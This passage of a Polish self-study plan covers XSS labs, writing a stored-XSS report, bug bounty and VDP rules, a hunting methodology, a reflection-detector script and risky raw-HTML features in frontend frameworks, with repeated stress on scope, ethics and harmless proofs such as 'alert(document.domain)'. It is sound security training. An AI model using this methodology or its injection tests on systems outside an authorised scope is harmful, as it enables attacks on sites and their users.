- 5 payloadów omijających proste filtry z opisem kontekstu.

## Sob: XSS do końca i mini-raport
cel: Masz komplet labów XSS i raport jednej podatności z realnym wpływem.
### Blok 1
1. Dokończ pozostałe labki XSS (różne konteksty i filtry).
### Blok 2
1. Napisz mini-raport stored XSS: kroki, dowód (nieszkodliwy `alert(document.domain)`), wpływ, naprawa (kodowanie + CSP).
2. W bug bounty dowodem jest `alert(document.domain)` albo `console.log` — nigdy realna kradzież danych innych użytkowników.
### Blok 3
1. „Umiem po tygodniu”: tłumaczysz 3 typy XSS i dobierasz payload do kontekstu.
2. Uzupełnij ściągę XSS i pojęcia do powtórki.
### Źródła
- lab: PortSwigger — XSS labs | https://portswigger.net/web-security/cross-site-scripting
- docs: OWASP — XSS Prevention | https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- docs: PayloadsAllTheThings — XSS | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection
### Zapamiętaj
- Dowód XSS w bug bounty: `alert(document.domain)`, bez szkody dla realnych użytkowników.
- Kontekst + kodowanie wyjścia to klucz zarówno do ataku, jak i obrony.
### Zanotuj
- Mini-raport XSS (do portfolio).
- Ściąga payloadów XSS per kontekst.

# Tydzień 14: XSS — pogłębienie i polowanie
pojęcia: XSS w bug bounty, zakres i zasady programu, polityka ujawniania, chaining (XSS + CSRF), XSS w SPA, sanityzacja (DOMPurify), raport z wpływem
film: Polowanie na XSS w praktyce | https://www.youtube.com/results?search_query=xss+bug+bounty+hunting+methodology
projekt: Pierwsza sesja polowania na programie VDP (tylko w zakresie) + zapis metodyki

## Pon: Zasady bug bounty i VDP
cel: Zanim zaczniesz szukać na żywo, rozumiesz zasady, zakres i etykę.
### Blok 1
1. Przeczytaj regulamin jednego publicznego programu VDP na [Intigriti](https://www.intigriti.com) albo [HackerOne](https://hackerone.com/opportunities/all). Zwróć uwagę na: zakres (in/out of scope), zakazane techniki, zasady ujawniania.
2. Zapisz złotą zasadę: testujesz TYLKO to, co jest w zakresie, i TYLKO technikami dozwolonymi w programie.
### Blok 2
1. Wybierz program VDP z szerokim zakresem i przyjazny początkującym. Przeczytaj poprzednie publiczne raporty, żeby poznać oczekiwania.
2. Zapisz swoją „umowę ze sobą”: brak DoS, brak dostępu do danych innych użytkowników, minimalny dowód.
### Źródła
- docs: Intigriti — programy | https://www.intigriti.com
- docs: HackerOne — directory | https://hackerone.com/opportunities/all
- docs: disclose.io — standardy ujawniania | https://disclose.io
### Zapamiętaj
- Poza zakresem = nielegalnie. Zakres i zasady czytasz PRZED pierwszym żądaniem.
- Reputacja researchera to etyka: minimalny dowód, zero szkód, czytelne zgłoszenie.
### Zanotuj
- Twoja checklista zasad przed testem (zakres, zakazy, dowód).

## Wt: Metodyka polowania na XSS
cel: Masz powtarzalny proces znajdowania XSS na realnej aplikacji w zakresie.
### Blok 1
1. Zbierz punkty wejścia: parametry URL, formularze, pola profilu, nagłówki odbijane w odpowiedzi.
2. Wstrzykuj nieszkodliwy znacznik (np. `cq1337`) i szukaj go w odpowiedzi. Gdzie wraca? W jakim kontekście?
### Blok 2
1. Tam, gdzie znacznik wraca bez kodowania, próbuj payloadu dopasowanego do kontekstu.
2. Automatyzuj wstępne wykrywanie reflekcji własnym skryptem (wysyła znacznik, zaznacza odbicia) — na celach w zakresie.
### Źródła
- docs: PortSwigger — XSS | https://portswigger.net/web-security/cross-site-scripting
- narzędzie: KnoXSS/dalfox (dalfox darmowy) | https://github.com/hahwul/dalfox
- docs: PayloadsAllTheThings — XSS | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection
### Zapamiętaj
- Najpierw znajdź odbicie nieszkodliwego znacznika, potem dobierz payload do kontekstu.
- Narzędzia (dalfox) przyspieszają, ale potwierdzenie i raport robisz sam.
### Zanotuj
- Twoja metodyka XSS w 6 krokach.

## Śr: Narzędzie — wykrywacz reflekcji
cel: Piszesz skrypt, który wstrzykuje unikatowy znacznik i pokazuje, gdzie i jak wraca.
### Blok 1
1. Skrypt bierze URL z parametrami, dla każdego parametru wstawia znacznik `cqXXXX`, pobiera odpowiedź i sprawdza, czy znacznik jest w treści.
2. Dla znalezionych: wypisz fragment wokół znacznika (kontekst) — HTML, atrybut czy JS.
### Blok 2
1. Dodaj kodowanie testowe: sprawdź, czy `<`, `>`, `"` wracają zakodowane (`&lt;`) czy dosłownie.
2. Ostrzeżenie w README i przerwy między żądaniami. Commit.
### Źródła
- docs: Requests | https://requests.readthedocs.io
- narzędzie: dalfox (wzór) | https://github.com/hahwul/dalfox
- docs: HackTricks — XSS | https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/index.html
### Zapamiętaj
- Reflekcja + brak kodowania `<>"` = silny sygnał XSS.
- Twój skrypt szuka kandydatów; człowiek potwierdza i opisuje.
### Zanotuj
- Kod wykrywacza reflekcji.

## Czw: Chaining i XSS w aplikacjach SPA
cel: Rozumiesz łączenie XSS z innymi błędami i specyfikę nowoczesnych frameworków.
### Blok 1
1. Przeczytaj o łączeniu XSS z CSRF i przejęciem konta — wpływ rośnie, gdy błędy się składają.
2. XSS w React/Angular/Vue: frameworki domyślnie kodują wyjście, ale `dangerouslySetInnerHTML`, `bypassSecurityTrustHtml` i `v-html` to furtki.
### Blok 2
1. Rozwiąż ewentualne pozostałe labki XSS związane z frameworkami/sanityzacją.
2. Zapisz rolę biblioteki [DOMPurify] jako obrony przy wstawianiu HTML.
### Źródła
- docs: PortSwigger — XSS in frameworks | https://portswigger.net/web-security/cross-site-scripting
- narzędzie: DOMPurify | https://github.com/cure53/DOMPurify
- docs: OWASP — DOM XSS Prevention | https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html
### Zapamiętaj
- Frameworki kodują domyślnie; XSS pojawia się tam, gdzie programista świadomie wstawia surowy HTML.
- Łączenie błędów (chaining) podnosi severity — pokaż pełny scenariusz w raporcie.
### Zanotuj
- Furtki na XSS w popularnych frameworkach.

## Sob: Pierwsza prawdziwa sesja polowania
cel: Przeprowadzasz legalną, ograniczoną sesję na programie VDP i dokumentujesz ją.
### Blok 1
1. Na wybranym programie VDP (w zakresie) poświęć czas na rekonesans i szukanie reflekcji/XSS swoją metodyką.
2. Dokumentuj wszystko: co testowałeś, gdzie, z jakim skutkiem — nawet jeśli nic nie znajdziesz, to buduje metodę.
### Blok 2
1. Jeśli znajdziesz podatność: napisz raport zgodny z zasadami programu i (jeśli dozwolone) zgłoś. Jeśli nie — zapisz, czego się nauczyłeś o tej aplikacji.
2. Zasada: pierwsze tygodnie często kończą się bez znaleziska. To normalne — liczy się powtarzalny proces.
### Blok 3
1. „Umiem po tygodniu”: masz metodykę i znasz zasady etyki.
2. Zaktualizuj notatkę 40-Bug-bounty: metodyka, programy, czego próbowałeś.
### Źródła
- docs: Intigriti | https://www.intigriti.com
- docs: HackerOne — Hacktivity | https://hackerone.com/hacktivity
- film: Realistyczne oczekiwania w bug bounty | https://www.youtube.com/results?search_query=bug+bounty+beginner+realistic+expectations
### Zapamiętaj
- Większość sesji nie kończy się znaleziskiem — wartość jest w metodzie i dokumentacji.
- Zgłaszasz tylko w zakresie, z minimalnym dowodem, zgodnie z zasadami programu.
### Zanotuj
- Dziennik polowania: program, zakres, co testowałeś, wynik, wnioski.
